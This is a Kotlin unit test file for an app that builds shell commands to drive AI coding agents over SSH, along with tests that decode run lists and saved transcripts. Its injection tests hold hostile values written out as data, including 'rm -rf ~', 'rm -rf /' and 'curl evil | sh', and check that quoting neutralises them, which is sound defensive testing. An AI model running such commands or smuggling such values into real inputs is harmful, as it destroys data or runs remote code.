package app.pervio.core.chat

import app.pervio.core.sessions.AgentBackend
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNull
import org.junit.Assert.assertTrue
import org.junit.Test

/**
 * The command line is the contract with the scripts. These are the lines the
 * iOS app sends for the same settings (SSHService.buildChatCommand,
 * buildStartRunCommand and their neighbours), written out whole.
 */
class ChatCommandsTest {
    private val base = TurnSettings(projectDir = "~/my proj", permissionMode = "default", deviceId = "dev-1", origin = "ORIGIN-1")
    private val hi = "aGk="   // "hi"

    @Test fun aClaudeChatTurn() {
        assertEquals("~/.pervio/bin/pervio-chat --text --dir '~/my proj' --perm 'default' --stop-tag abc123 --device 'dev-1'" +
            " --approve-sid 'S-1' --prompt-b64 $hi",
            ChatCommands.chat(base, "hi", resume = null, approveSid = "S-1", stopTag = "abc123"))
        assertEquals("~/.pervio/bin/pervio-chat --text --dir '~/my proj' --perm 'default' --device 'dev-1'" +
            " --resume 'sess-9' --model 'opus' --effort 'high' --prompt-b64 $hi",
            ChatCommands.chat(base.copy(model = "opus", effort = "high"), "hi", resume = "sess-9"))
    }

    @Test fun aCodexChatTurnCarriesItsOwnPermissionAxis() {
        val codex = base.copy(backend = AgentBackend.Codex, model = "gpt-5.2", effort = "low",
            codexSandbox = "workspace-write", codexReviewer = "user", codexServiceTier = "fast", provider = "glm")
        assertEquals("~/.pervio/bin/pervio-chat --text --dir '~/my proj' --perm 'default' --device 'dev-1' --backend codex" +
            " --sandbox 'workspace-write' --reviewer user --service-tier 'fast' --provider 'glm' --resume 'T1'" +
            " --model 'gpt-5.2' --effort 'low' --approve-sid 'S-1' --prompt-b64 $hi",
            ChatCommands.chat(codex, "hi", resume = "T1", approveSid = "S-1"))
        val plain = ChatCommands.chat(base.copy(backend = AgentBackend.Codex), "hi", null)
        assertTrue(plain, plain.contains("--backend codex --sandbox 'danger-full-access' --prompt-b64"))
        assertFalse("the default reviewer is left unsaid", plain.contains("--reviewer"))
    }

    @Test fun cursorHasNoEffortNoProviderAndNoWayToAsk() {
        val cursor = base.copy(backend = AgentBackend.Cursor, model = "auto", effort = "high", provider = "glm")
        assertEquals("~/.pervio/bin/pervio-chat --text --dir '~/my proj' --perm 'default' --device 'dev-1' --backend cursor" +
            " --model 'auto' --prompt-b64 $hi",
            ChatCommands.chat(cursor, "hi", resume = null, approveSid = "S-1"))
    }

    @Test fun flagsAnOlderScriptWouldRejectAreSentOnlyWhenAskedFor() {
        val plain = ChatCommands.chat(base, "hi", null)
        for (flag in listOf("--pervio-context", "--lang", "--stop-tag", "--backend", "--approve-sid", "--extra-dir", "--provider", "--resume", "--model", "--effort"))
            assertFalse("$flag in: $plain", plain.contains(flag))
        assertTrue(ChatCommands.chat(base, "hi", null, pervioContext = true, english = true).contains("--pervio-context --lang en"))
        assertFalse("the language rides only with the context flag", ChatCommands.chat(base, "hi", null, english = true).contains("--lang"))
        val dirs = ChatCommands.chat(base, "hi", null, extraDirs = listOf("/a b/notes", "", "~/x"))
        assertTrue(dirs, dirs.contains("--extra-dir '/a b/notes' --extra-dir '~/x' --prompt-b64"))
        assertFalse("a tag that is not one of ours is not sent", ChatCommands.chat(base, "hi", null, stopTag = "a b;rm").contains("--stop-tag"))
    }

    @Test fun aRunSaysWhoStartedItAndFromWhere() {
        assertEquals("~/.pervio/bin/pervio-run start --dir '~/my proj' --perm 'default' --device 'dev-1' --origin 'ORIGIN-1'" +
            " --approve-sid 'S-1' --resume 'sess-9' --prompt-b64 $hi",
            ChatCommands.runStart(base, "hi", resume = "sess-9", approveSid = "S-1"))
        val codex = ChatCommands.runStart(base.copy(backend = AgentBackend.Codex, codexReviewer = "user"), "hi", null,
            extraDirs = listOf("/a b/notes"), pervioContext = true, english = true)
        assertEquals("~/.pervio/bin/pervio-run start --dir '~/my proj' --perm 'default' --device 'dev-1' --origin 'ORIGIN-1'" +
            " --pervio-context --lang en --backend codex --sandbox 'danger-full-access' --reviewer user" +
            " --extra-dir '/a b/notes' --prompt-b64 $hi", codex)
        assertFalse(ChatCommands.runStart(base, "hi", null, approveSid = "not ok").contains("--approve-sid"))
    }

    @Test fun theRestOfARunsCommands() {
        assertEquals("~/.pervio/bin/pervio-run tail --run 'r1' --from 0", ChatCommands.runTail(base, "r1"))
        assertEquals("~/.pervio/bin/pervio-run tail --run 'r1' --from 4096", ChatCommands.runTail(base, "r1", 4096))
        assertEquals("~/.pervio/bin/pervio-run say --run 'r1' --prompt-b64 '$hi'; echo \"rc=\$?\"", ChatCommands.runSay(base, "r1", "hi"))
        assertEquals("~/.pervio/bin/pervio-run stop-task --run 'r1' --task 't 1'; echo \"rc=\$?\"", ChatCommands.runStopTask(base, "r1", "t 1"))
        assertEquals("~/.pervio/bin/pervio-run list --device 'dev-1' --under '~/my proj'", ChatCommands.runList(base))
        assertEquals("~/.pervio/bin/pervio-run list --device 'dev-1' --dir '/srv/app'", ChatCommands.runList(base, "/srv/app"))
        assertEquals("~/.pervio/bin/pervio-run list --device 'dev-1' --under '~'", ChatCommands.runList(base.copy(projectDir = " ")))
        assertEquals("~/.pervio/bin/pervio-run status --run 'r1'", ChatCommands.runStatus(base, "r1"))
        assertEquals("~/.pervio/bin/pervio-run stop --run 'r1'", ChatCommands.runStop(base, "r1"))
    }

    @Test fun theAnswerToAStoppedTool() {
        assertEquals("~/.pervio/bin/pervio-chat respond --sid 'S-1' --request-id 'req 1' --behavior 'allow'",
            ChatCommands.respond(base, "S-1", "req 1", "allow"))
        assertEquals("~/.pervio/bin/pervio-chat respond --sid 'S-1' --request-id 'r' --behavior 'deny' --message 'don'\\''t'",
            ChatCommands.respond(base, "S-1", "r", "deny", "don't"))
    }

    @Test fun stoppingAChatTurnEndsTheProcessItsTagNames() {
        assertEquals("t=\"\$HOME/.pervio/chat-live/abc123.pid\"; if [ -f \"\$t\" ]; then pid=\$(cat \"\$t\"); " +
            "pg=\$(ps -o pgid= -p \"\$pid\" 2>/dev/null | tr -d \" \"); " +
            "if [ \"\$pg\" = \"\$pid\" ]; then kill -TERM -- -\"\$pg\" 2>/dev/null; " +
            "else pkill -TERM -P \"\$pid\" 2>/dev/null; kill -TERM \"\$pid\" 2>/dev/null; fi; rm -f \"\$t\"; fi",
            ChatCommands.stopChat("abc123"))
        assertNull(ChatCommands.stopChat("../../etc"))
        assertNull(ChatCommands.stopChat(""))
    }

    @Test fun readingTheSavedConversation() {
        assertEquals("~/.pervio/bin/pervio-sessions transcript --dir '~/my proj' --session 's1' --limit 60", ChatCommands.transcript(base, "s1"))
        assertEquals("~/.pervio/bin/pervio-sessions transcript --dir '~/my proj' --session 's1' --limit 60 --backend codex",
            ChatCommands.transcript(base.copy(backend = AgentBackend.Codex), "s1"))
    }

    @Test fun aPastToolCallsDetailIsAskedForById() {
        assertEquals("~/.pervio/bin/pervio-sessions tool-detail --dir '~/my proj' --session 's1' --tool-id 'toolu_01'", ChatCommands.toolDetail(base, "s1", "toolu_01"))
        val row = app.pervio.core.events.ToolCall("Edit", "Edit  .../a.kt", toolUseId = "toolu_01")
        val full = ChatDecoding.toolDetail("""{"oldString": "a", "newString": "b"}""", row)
        assertEquals("a", full.oldString); assertEquals("b", full.newString); assertTrue(full.hasDetail)
        assertEquals("Edit  .../a.kt", full.label)
        assertEquals("nothing readable leaves the row as it was", row, ChatDecoding.toolDetail("no such session", row))
        assertEquals(row, ChatDecoding.toolDetail("{}", row))
    }

    @Test fun whatIsQuotedCannotCarryACommand() {
        val evil = base.copy(projectDir = "~/x'; rm -rf ~; '", launcherDir = "~/bin; curl evil | sh", deviceId = "d")
        val cmd = ChatCommands.chat(evil, "hi", resume = "s'; id; '")
        assertTrue("a folder that is not a plain path falls back to the default", cmd.startsWith("~/.pervio/bin/pervio-chat "))
        assertTrue(cmd, cmd.contains("--dir '~/x'\\''; rm -rf ~; '\\'''"))
        assertTrue(cmd, cmd.contains("--resume 's'\\''; id; '\\'''"))
        assertEquals("abc.DEF_1-2", ChatCommands.sanitizeDeviceId("abc.DEF_1-2;\$() /'\"`"))
        assertEquals("unknown-device", ChatCommands.sanitizeDeviceId(";;"))
    }

    // ---- reading what comes back

    @Test fun theRunListReadsRowByRowAndNeverTurnsABadAnswerIntoNoRuns() {
        val runs = ChatDecoding.runs("""[
            {"runId":"r1","sessionId":"s1","dir":"/srv/app","preview":"build it","started":1790000000,"state":"running","bytes":2048,
             "replied":false,"waiting":true,"approveSid":"S-1","accepting":true,"turnFrom":512,"lastTaken":"and the tests",
             "background":[{"taskId":"b1","description":"npm test","taskType":"local_bash","tokens":"n/a","ambient":false},{"taskId":"b2","ambient":true}]},
            {"runId":"r2","state":"running","replied":true,"started":"yesterday","origin":""},
            {"sessionId":"no id"}, 7]""")
        assertEquals(listOf("r1", "r2"), runs.map { it.runId })
        val r1 = runs[0]
        assertTrue(r1.isRunning); assertTrue(r1.waiting); assertTrue(r1.accepting)
        assertEquals("S-1", r1.approveSid); assertEquals(512L, r1.turnFrom); assertEquals("and the tests", r1.lastTaken)
        assertEquals(listOf("b1"), r1.shownBackground.map { it.taskId })
        assertNull("a field of the wrong kind is as good as missing", r1.background[0].tokens)
        assertFalse("answered and waiting is not running", runs[1].isRunning)
        assertEquals(0L, runs[1].started); assertNull(runs[1].origin)

        assertTrue(ChatDecoding.runs("[]").isEmpty())
        for (bad in listOf("", "bash: pervio-run: command not found", "{\"error\":\"x\"}", "[{\"runId\":\"r1\"")) {
            try {
                ChatDecoding.runs(bad)
                throw AssertionError("read as a list: $bad")
            } catch (_: UnreadableAnswer) {
            }
        }
    }

    @Test fun theSmallAnswers() {
        assertEquals("r9", ChatDecoding.runId("Last login: today\n{\"runId\": \"r9\"}\n"))
        assertNull(ChatDecoding.runId("{\"runId\": \"\"}")); assertNull(ChatDecoding.runId("no such dir"))
        assertEquals("failed" to "thread already has an active writer", ChatDecoding.runState("{\"state\":\"failed\",\"error\":\"thread already has an active writer\"}"))
        assertEquals("" to "", ChatDecoding.runState("connection reset"))
        assertTrue(ChatDecoding.accepted("{\"accepted\": true}\nrc=0")); assertFalse(ChatDecoding.accepted("{\"accepted\": false}\nrc=4"))
        val e = ChatDecoding.engines("""{"claude": "/opt/homebrew/bin/claude", "codex": "", "cursor": "", "tmux": "/usr/bin/tmux", "providers": [], "presets": [], "probeError": "", "cursorKey": false, "cursorLogin": false}""")
        assertEquals("/opt/homebrew/bin/claude", e.claude); assertEquals("", e.codex); assertTrue(e.any)
    }

    @Test fun namingPinningAndDeletingAreTheCommandsTheIosAppSends() {
        val s = TurnSettings(launcherDir = "~/.pervio/bin", projectDir = "~/my app")
        assertEquals("~/.pervio/bin/pervio-sessions meta --session 'abc' --title-b64 5paw5ZCN", ChatCommands.rename(s, "abc", " 新名 "))
        assertEquals("an empty name puts the conversation's own words back",
            "~/.pervio/bin/pervio-sessions meta --session 'abc' --clear-title", ChatCommands.rename(s, "abc", "   "))
        assertEquals("~/.pervio/bin/pervio-sessions delete --dir '~/my app' --session 'abc'", ChatCommands.delete(s, "abc"))
        assertEquals("a Codex thread is looked for among Codex's files",
            "~/.pervio/bin/pervio-sessions delete --dir '~/my app' --session 'abc' --backend codex", ChatCommands.delete(s, "abc", AgentBackend.Codex))
        assertEquals("~/.pervio/bin/pervio-sessions pin --dir '~/my app' --session 'abc' --at 1800000000", ChatCommands.pin(s, "abc", 1_800_000_000))
        assertEquals("~/.pervio/bin/pervio-sessions unpin --session 'abc'", ChatCommands.unpin(s, "abc"))
        // An id is never trusted to be plain.
        assertEquals("~/.pervio/bin/pervio-sessions unpin --session 'a'\\''; rm -rf /'", ChatCommands.unpin(s, "a'; rm -rf /"))
    }

    // The same frozen samples the iOS decoding tests read (ios/Tests/Fixtures).
    private fun fixture(name: String) = java.io.File("../../ios/Tests/Fixtures/$name").also {
        assertTrue("fixture missing: ${it.path}", it.isFile)
    }.readText()

    @Test fun theSharedTranscriptSampleKeepsBlockOrderAndToolDetail() {
        val turns = ChatDecoding.transcript(fixture("transcript.json"))
        assertEquals(listOf("user", "assistant", "user"), turns.map { it.role })
        val assistant = turns[1]
        assertEquals("先看 ServerProfile 再看 Keychain", assistant.thinking)
        assertEquals(listOf("Edit  .../Sources/Login.swift"), assistant.tools)
        val blocks = assistant.blocks!!
        assertEquals(listOf("thinking", "text", "tool", "text"), blocks.map { it.t })
        val tool = blocks.first { it.t == "tool" }
        assertEquals("toolu_01", tool.id); assertEquals("Edit", tool.name)
        assertEquals("/home/pervio/app/Sources/Login.swift", tool.filePath)
        assertEquals("Edit", tool.toolCall.name); assertEquals("toolu_01", tool.toolCall.toolUseId)

        // …and the screen shows it in that order.
        val reply = Conversation().loaded(turns).messages[1]
        assertEquals(listOf("Thinking", "Text", "Tool", "Text"), reply.segments.map { it::class.simpleName })
        assertEquals(assistant.text, reply.text)
    }

    /**
     * A saved Codex conversation, as the real pervio-sessions hands it over (the same frozen sample the iOS
     * tests read): every turn's words are in `text` and its `blocks` is an EMPTY list. The reply's words are
     * what the screen shows. The app used to take the empty list for the whole reply, and a Codex conversation
     * opened again from the list showed what the person had said and none of the answers (2026-12-01).
     */
    @Test fun aSavedCodexReplyComesWithAnEmptyListOfParts_andItsWordsAreShown() {
        val turns = ChatDecoding.transcript(fixture("transcript-codex.json"))
        assertEquals(listOf("user", "assistant"), turns.map { it.role })
        val saved = turns[1]
        assertEquals("the shape this is about", emptyList<TranscriptBlock>(), saved.blocks)
        assertEquals("看完了,连接层没问题。", saved.text)

        val shown = Conversation().loaded(turns).messages
        assertEquals(listOf(Role.User, Role.Assistant), shown.map { it.role })
        assertEquals(listOf(Segment.Text("看完了,连接层没问题。")), shown[1].segments)
    }

    /** The rule itself, as the iOS app has it: the parts in order when there are some; otherwise thinking, tool rows, words. */
    @Test fun aSavedReplyShowsItsPartsWhenThereAreSome_andItsWordsWhenThereAreNone() {
        fun shown(turn: TranscriptTurn) = Conversation().loaded(listOf(TranscriptTurn("user", "q"), turn)).messages[1].segments

        // Parts in order: they are the reply, and its words are not written a second time after them.
        val inOrder = TranscriptTurn("assistant", "first\n\nsecond", tools = listOf("Read  a.txt"), thinking = "hm",
            blocks = listOf(TranscriptBlock("thinking", "hm"), TranscriptBlock("text", "first"), TranscriptBlock("tool", "Read  a.txt", name = "Read"), TranscriptBlock("text", "second")))
        assertEquals(listOf("Thinking", "Text", "Tool", "Text"), shown(inOrder).map { it::class.simpleName })
        assertEquals(listOf("first", "second"), shown(inOrder).filterIsInstance<Segment.Text>().map { it.text })

        // An empty list (a saved Codex reply) and no list at all (a computer with older scripts): the same.
        for (blocks in listOf(emptyList<TranscriptBlock>(), null)) {
            val apart = TranscriptTurn("assistant", "the words", tools = listOf("Read  a.txt"), thinking = "hm", blocks = blocks)
            assertEquals("blocks=$blocks", listOf("Thinking", "Tool", "Text"), shown(apart).map { it::class.simpleName })
            assertEquals(listOf(Segment.Text("the words")), shown(apart).filterIsInstance<Segment.Text>())
        }
        // Parts of a kind this app does not know are not the reply either: its words still are.
        assertEquals(listOf(Segment.Text("still said")), shown(TranscriptTurn("assistant", "still said", blocks = listOf(TranscriptBlock("hologram", "?")))))
        // And a reply with nothing in it shows nothing.
        assertEquals(emptyList<Segment>(), shown(TranscriptTurn("assistant", "", blocks = emptyList())))
    }

    @Test fun theSharedRunListSampleReadsItsStates() {
        val runs = ChatDecoding.runs(fixture("runs-list.json"))
        assertEquals(listOf("a10000000002", "a10000000001", "a10000000003"), runs.map { it.runId })
        assertEquals(listOf("running", "done", "failed"), runs.map { it.state })
        assertTrue(runs[0].isRunning); assertEquals("codex", runs[0].backend)
        assertTrue(runs[2].isFailed)
        assertEquals("1a2b3c4d-0000-4000-8000-00000000aaaa", runs[1].sessionId)
        assertEquals("整理今天的论文", runs[1].preview)
        assertNull("an empty sid is none", runs[0].approveSid)
    }

    @Test fun theSavedConversationsShape() {
        val turns = ChatDecoding.transcript("""[{"role":"user","text":"hi","tools":[]},
            {"role":"assistant","text":"ok","tools":["Bash  ls"],"thinking":"hm","blocks":[{"t":"tool","v":"Bash  ls","id":"t1","name":"Bash"},{"t":"text","v":"ok"}]},
            {"role":"user","text":"more","mid":true,"via":"relay"}]""")
        assertEquals(listOf("user", "assistant", "user"), turns.map { it.role })
        assertEquals("t1", turns[1].blocks!![0].toolCall.toolUseId)
        assertEquals("Bash  ls", turns[1].blocks!![0].toolCall.label)
        assertEquals(true, turns[2].mid); assertEquals("relay", turns[2].via)
        assertNull(turns[0].blocks)
    }
}
